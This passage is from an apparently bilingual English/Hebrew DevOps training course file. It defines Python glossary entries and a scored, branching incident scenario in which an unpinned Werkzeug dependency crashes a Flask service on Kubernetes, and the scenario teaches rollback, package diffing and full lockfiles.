});

INFRA.glossary.push({ term: "subprocess.run", track: "python", def: { en: "The stdlib way to run external commands: pass a list of args (no shell), check=True to raise on failure, and a timeout.", he: "הדרך של הספרייה הסטנדרטית להריץ פקודות חיצוניות: מעבירים list של ארגומנטים (בלי shell), check=True כדי לזרוק בכישלון, ו-timeout." }, lesson: "py-stdlib-for-infra", aliases: ["subprocess"] });
INFRA.glossary.push({ term: "ThreadPoolExecutor", track: "python", def: { en: "A concurrent.futures pool that runs functions on a bounded set of threads; ideal for parallel IO-bound calls (SSH, HTTP) despite the GIL.", he: "pool של concurrent.futures שמריץ פונקציות על סט מוגבל של threads; אידיאלי לקריאות IO-bound במקביל (SSH, HTTP) למרות ה-GIL." }, lesson: "py-stdlib-for-infra", aliases: ["concurrent.futures", "ProcessPoolExecutor"] });
INFRA.glossary.push({ term: "pathlib", track: "python", def: { en: "The stdlib object-oriented filesystem path API (Path('/etc') / 'app.toml', read_text, glob, mkdir), replacing os.path string juggling.", he: "ה-API של הספרייה הסטנדרטית לנתיבים כאובייקטים (Path('/etc') / 'app.toml', read_text, glob, mkdir), במקום משחקי מחרוזות עם os.path." }, lesson: "py-stdlib-for-infra" });

INFRA.scenarios.push({
  id: "py-dependency-drift",
  icon: "🐍",
  title: { en: "Works on my machine: the transitive dependency that moved", he: "אצלי זה עובד: התלות הטרנזיטיבית שזזה" },
  start: "s1",
  steps: {
    s1: {
      text: { en: "14:07. A one-line copy change to the 'orders-api' Flask service was deployed 10 minutes ago. The rollout is stuck: new Pods are in CrashLoopBackOff, old Pods still serve traffic, but the HPA wants to scale up and can't. The developer says 'it runs fine on my laptop'. What do you do first?", he: "14:07. שינוי של שורה אחת בטקסט בשירות ה-Flask בשם 'orders-api' נפרס לפני 10 דקות. ה-rollout תקוע: ה-Pods החדשים ב-CrashLoopBackOff, ה-Pods הישנים עדיין מגישים traffic, אבל ה-HPA רוצה להגדיל ולא מצליח. המפתח אומר 'אצלי בלפטופ זה רץ מצוין'. מה אתה עושה קודם?" },
      data: "$ kubectl -n orders get pods\nNAME                          READY   STATUS             RESTARTS   AGE\norders-api-7d9c5b7f6-2xkqp    0/1     CrashLoopBackOff   6          9m\norders-api-7d9c5b7f6-9wq7d    0/1     CrashLoopBackOff   6          9m\norders-api-5f6b8c9d4-lmv2r    1/1     Running            0          3d\norders-api-5f6b8c9d4-t8hcz    1/1     Running            0          3d\n\n$ kubectl -n orders logs orders-api-7d9c5b7f6-2xkqp\n  File \"/app/.venv/lib/python3.12/site-packages/flask/app.py\", line 30, in <module>\n    from werkzeug.urls import url_quote\nImportError: cannot import name 'url_quote' from 'werkzeug.urls'",
      choices: [
        { label: { en: "Roll back now: kubectl rollout undo, which points the Deployment back at the previous ReplicaSet and its image", he: "rollback עכשיו: kubectl rollout undo, שמחזיר את ה-Deployment ל-ReplicaSet הקודם ול-image שלו" }, next: "s2", score: 15,
          feedback: { en: "Mitigate first. The old ReplicaSet references the old image, which contains the old, working dependency set.", he: "קודם מקטינים נזק. ה-ReplicaSet הישן מצביע על ה-image הישן, שמכיל את סט התלויות הישן שעובד." } },
        { label: { en: "Revert the copy change in git and let the pipeline build and deploy the revert", he: "לעשות revert לשינוי הטקסט ב-git ולתת ל-pipeline לבנות ולפרוס את ה-revert" }, next: "s1b", score: -10,
          feedback: { en: "The copy change can't cause an ImportError inside Flask. And the pipeline rebuilds the image from scratch, so it will resolve dependencies again.", he: "שינוי טקסט לא יכול לגרום ל-ImportError בתוך Flask. וה-pipeline בונה את ה-image מאפס, כך שהוא יפתור שוב את התלויות." } },
        { label: { en: "Delete the crashing Pods so they get rescheduled on other nodes", he: "למחוק את ה-Pods שקורסים כדי שיתוזמנו על nodes אחרים" }, next: "s1c", score: -5,
          feedback: { en: "An ImportError is in the image, not the node. Every replacement Pod crashes the same way.", he: "ImportError נמצא ב-image, לא ב-node. כל Pod חלופי יקרוס באותה דרך." } }
      ]
    },
    s1b: {
      text: { en: "14:24. The revert built and deployed. Same CrashLoopBackOff, same ImportError. A rebuild of yesterday's code produced a broken image too. Traffic is rising toward the evening peak.", he: "14:24. ה-revert נבנה ונפרס. אותו CrashLoopBackOff, אותו ImportError. גם build מחדש של הקוד של אתמול יצר image שבור. ה-traffic עולה לקראת שיא הערב." },
      choices: [
        { label: { en: "Stop rebuilding. Roll back to the previous ReplicaSet / image digest that is still running", he: "להפסיק לבנות מחדש. לעשות rollback ל-ReplicaSet הקודם, ל-digest של ה-image שעדיין רץ" }, next: "s2", score: 5,
          feedback: { en: "Right move, 17 minutes late. A known-good artifact beats a rebuild of known-good source.", he: "המהלך הנכון, באיחור של 17 דקות. artifact שידוע שעובד עדיף על build מחדש של קוד שידוע שעובד." } },
        { label: { en: "Rebuild again with --no-cache, maybe the cache is corrupt", he: "לבנות שוב עם --no-cache, אולי ה-cache מקולקל" }, next: "lose", score: -15,
          feedback: { en: "Without a cache the resolver fetches even fresher versions. It fails the same way and you lose another 15 minutes during the peak.", he: "בלי cache ה-resolver מושך גרסאות אפילו חדשות יותר. זה נכשל באותה דרך ואתה מאבד עוד 15 דקות בזמן השיא." } }
      ]
    },
    s1c: {
      text: { en: "The new Pods land on other nodes and crash with the identical ImportError. Two minutes lost.", he: "ה-Pods החדשים נוחתים על nodes אחרים וקורסים עם אותו ImportError בדיוק. שתי דקות הלכו." },
      choices: [
        { label: { en: "Roll back to the previous ReplicaSet", he: "rollback ל-ReplicaSet הקודם" }, next: "s2", score: 5,
          feedback: { en: "Good. Image problems are fixed by changing the image.", he: "טוב. בעיות של image פותרים על ידי החלפת ה-image." } }
      ]
    },
    s2: {
      text: { en: "Rolled back. All Pods run the old image, errors are gone, the HPA scales out. Now: why does a fresh build fail when the code barely changed? The Dockerfile runs 'pip install -r requirements.txt'.", he: "ה-rollback בוצע. כל ה-Pods מריצים את ה-image הישן, השגיאות נעלמו, ה-HPA מגדיל. עכשיו: למה build חדש נכשל כשהקוד כמעט לא השתנה? ה-Dockerfile מריץ 'pip install -r requirements.txt'." },
      data: "requirements.txt\n  flask==2.2.5\n  gunicorn==21.2.0\n  psycopg2-binary==2.9.9\n  boto3\n\nDockerfile\n  FROM python:3.12-slim\n  COPY requirements.txt .\n  RUN pip install -r requirements.txt\n  COPY . .",
      choices: [
        { label: { en: "Diff the installed packages: run pip freeze in the old image and in the new broken image", he: "להשוות את החבילות המותקנות: להריץ pip freeze ב-image הישן וב-image החדש השבור" }, next: "s3", score: 15,
          feedback: { en: "Compare the artifacts, not the source. The difference is in what got installed.", he: "משווים את ה-artifacts, לא את הקוד. ההבדל הוא במה שהותקן." } },
        { label: { en: "Ask the developer to push their laptop's venv into the image since it works there", he: "לבקש מהמפתח לדחוף את ה-venv מהלפטופ שלו לתוך ה-image, כי שם זה עובד" }, next: "s2b", score: -10,
          feedback: { en: "A venv is tied to its absolute path, OS and interpreter build. A macOS venv can't even run in a Linux container.", he: "venv קשור לנתיב המוחלט, למערכת ההפעלה ול-build של ה-interpreter. venv מ-macOS אפילו לא ירוץ ב-container של Linux." } }
      ]
    },
    s2b: {
      text: { en: "The copied venv fails immediately: its bin/python symlink points at /opt/homebrew/... which doesn't exist in the container, and its wheels are macOS arm64 builds.", he: "ה-venv שהועתק נכשל מיד: ה-symlink של bin/python מצביע על /opt/homebrew/... שלא קיים ב-container, וה-wheels שבו נבנו ל-macOS arm64." },
      choices: [
        { label: { en: "Go back to comparing pip freeze between the old and new images", he: "לחזור להשוואה של pip freeze בין ה-image הישן לחדש" }, next: "s3", score: 5,
          feedback: { en: "Back on track.", he: "חזרת למסלול." } }
      ]
    },
    s3: {
      text: { en: "The diff is small. Flask is pinned, but its dependency Werkzeug isn't. Flask 2.2 only requires Werkzeug>=2.2.2, so the rebuild pulled the brand-new Werkzeug 3.0, which removed url_quote. The developer's laptop venv was created months ago and still has 2.3.7. What is the fix you ship today?", he: "ההבדל קטן. Flask נעול, אבל התלות שלו Werkzeug לא. Flask 2.2 דורש רק Werkzeug>=2.2.2, אז ה-build מחדש משך את Werkzeug 3.0 החדש לגמרי, שהסיר את url_quote. ה-venv בלפטופ של המפתח נוצר לפני חודשים ועדיין יש בו 2.3.7. איזה תיקון אתה מוציא היום?" },
      data: "$ diff <(docker run --rm orders-api@sha256:5f6b... pip freeze) <(docker run --rm orders-api@sha256:7d9c... pip freeze)\n< boto3==1.34.162\n> boto3==1.35.24\n< botocore==1.34.162\n> botocore==1.35.24\n< Werkzeug==2.3.7\n> Werkzeug==3.0.0",
      choices: [
        { label: { en: "Generate a full lock with hashes for every transitive dependency (uv lock or pip-compile --generate-hashes), install it with uv sync --frozen in the Dockerfile, and fail CI if the lock is stale", he: "לייצר lock מלא עם hashes לכל תלות טרנזיטיבית (uv lock או pip-compile --generate-hashes), להתקין אותו עם uv sync --frozen ב-Dockerfile, ולהכשיל את ה-CI אם ה-lock לא מעודכן" }, next: "s4", score: 15,
          feedback: { en: "This fixes the class of bug, not just Werkzeug. boto3 was floating too; next week it would be something else.", he: "זה מתקן את כל משפחת הבאגים, לא רק את Werkzeug. גם boto3 צף; בשבוע הבא זה היה משהו אחר." } },
        { label: { en: "Add 'Werkzeug<3' to requirements.txt and redeploy", he: "להוסיף 'Werkzeug<3' ל-requirements.txt ולפרוס מחדש" }, next: "s4", score: 5,
          feedback: { en: "Unblocks today, but every other transitive dependency still floats. Fine as a hotfix only if the lockfile follows this week.", he: "משחרר את היום, אבל כל שאר התלויות הטרנזיטיביות עדיין צפות. בסדר כ-hotfix רק אם ה-lockfile מגיע עוד השבוע." } },
        { label: { en: "Upgrade to Flask 3 right now so it matches Werkzeug 3", he: "לשדרג עכשיו ל-Flask 3 כדי שיתאים ל-Werkzeug 3" }, next: "s3b", score: -5,
          feedback: { en: "A major framework upgrade under incident pressure, untested, on a Friday-style afternoon. It also leaves everything else unpinned.", he: "שדרוג major של framework בלחץ של תקלה, בלי בדיקות, באחר צהריים של יום שישי. וגם כל השאר נשאר לא נעול." } }
      ]
    },
    s3b: {
      text: { en: "Flask 3 builds, but two extensions the service uses haven't released compatible versions, and the test suite has 14 failures. You are now debugging a migration instead of fixing the build.", he: "Flask 3 נבנה, אבל שתי הרחבות שהשירות משתמש בהן עוד לא שחררו גרסאות תואמות, ויש 14 כשלונות בבדיקות. עכשיו אתה מדבג מיגרציה במקום לתקן את ה-build." },
      choices: [
        { label: { en: "Park the upgrade in its own PR; pin the current working set with a full lockfile first", he: "להעביר את השדרוג ל-PR נפרד; קודם לנעול את הסט שעובד היום עם lockfile מלא" }, next: "s4", score: 5,
          feedback: { en: "Stabilize first, upgrade deliberately later.", he: "קודם מייצבים, ואחר כך משדרגים בצורה מכוונת." } }
      ]
    },
    s4: {
      text: { en: "The locked build passes and goes to staging. Before prod: how does this artifact get to production?", he: "ה-build הנעול עובר ומגיע ל-staging. לפני פרודקשן: איך ה-artifact הזה מגיע לפרודקשן?" },
      choices: [
        { label: { en: "Promote the exact image digest tested in staging to prod; never rebuild per environment", he: "לקדם לפרודקשן את אותו digest בדיוק שנבדק ב-staging; אף פעם לא build מחדש לכל סביבה" }, next: "s5", score: 15,
          feedback: { en: "Build once, promote by digest. What you tested is byte-for-byte what you run.", he: "build פעם אחת, וקידום לפי digest. מה שבדקת זה בדיוק, עד הבית, מה שרץ." } },
        { label: { en: "Let the prod pipeline build its own image from the same commit, as it does today", he: "לתת ל-pipeline של פרודקשן לבנות image משלו מאותו commit, כמו היום" }, next: "s5", score: 0,
          feedback: { en: "With a lock and hashes this is now mostly reproducible, but the base image tag (python:3.12-slim) still moves. Pin it by digest, or better, promote the tested image.", he: "עם lock ו-hashes זה כבר כמעט משוחזר, אבל ה-tag של ה-image הבסיסי (python:3.12-slim) עדיין זז. נעל אותו לפי digest, או עדיף, קדם את ה-image שנבדק." } }
      ]
    },
    s5: {
      text: { en: "Prod is healthy on the new image. Last decision: how do you keep this from happening again without freezing dependencies forever?", he: "פרודקשן בריא עם ה-image החדש. החלטה אחרונה: איך מונעים חזרה של זה בלי להקפיא את התלויות לנצח?" },
      choices: [
        { label: { en: "Renovate/Dependabot opens grouped weekly PRs that update uv.lock and run the full test suite; nightly pip-audit on the lock; developers run uv sync so laptops match the lock too", he: "Renovate/Dependabot פותחים PRs שבועיים מקובצים שמעדכנים את uv.lock ומריצים את כל הבדיקות; pip-audit לילי על ה-lock; המפתחים מריצים uv sync כדי שגם הלפטופים יתאימו ל-lock" }, next: "win", score: 15,
          feedback: { en: "Upgrades become small, tested, reviewable events instead of surprises during deploys, and 'works on my machine' disappears because every machine installs the same lock.", he: "שדרוגים הופכים לאירועים קטנים, בדוקים ושאפשר לסקור, במקום הפתעות בזמן deploy, ו'אצלי זה עובד' נעלם כי כל מכונה מתקינה את אותו lock." } },
        { label: { en: "Never update dependencies again; the lock is the lock", he: "לא לעדכן תלויות יותר אף פעם; ה-lock הוא ה-lock" }, next: "lose", score: -10,
          feedback: { en: "In a year you are 40 CVEs behind and the eventual upgrade is a multi-month migration.", he: "בעוד שנה אתה 40 CVEs מאחור, והשדרוג שבסוף יגיע הוא מיגרציה של כמה חודשים." } }
      ]
    },
    win: {
      text: { en: "Resolved. Rollback by image in minutes, root cause found by diffing installed packages, a full lockfile with hashes installed with --frozen, one image promoted by digest, and dependency updates moved into tested weekly PRs. Postmortem action item: lint that fails CI when requirements are not fully locked.", he: "נפתר. rollback לפי image תוך דקות, שורש הבעיה נמצא בהשוואה של החבילות המותקנות, lockfile מלא עם hashes שמותקן עם --frozen, image אחד שמקודם לפי digest, ועדכוני תלויות שעברו ל-PRs שבועיים עם בדיקות. משימה מה-postmortem: בדיקה שמכשילה את ה-CI כשה-requirements לא נעולים במלואם." },
      end: "win"
    },
    lose: {
      text: { en: "The incident ran long, or the fix left the next one primed. The lesson: an unlocked dependency graph means every build is a new, untested release. Roll back by artifact, diff what got installed, lock everything with hashes, and make upgrades deliberate.", he: "התקלה נמשכה זמן רב, או שהתיקון השאיר את הבאה מוכנה לפיצוץ. הלקח: גרף תלויות לא נעול פירושו שכל build הוא release חדש שלא נבדק. עושים rollback לפי artifact, משווים מה הותקן, נועלים הכל עם hashes, והופכים שדרוגים למכוונים." },
      end: "lose"
    }
  },
  lessons: ["py-packaging-envs"]
});
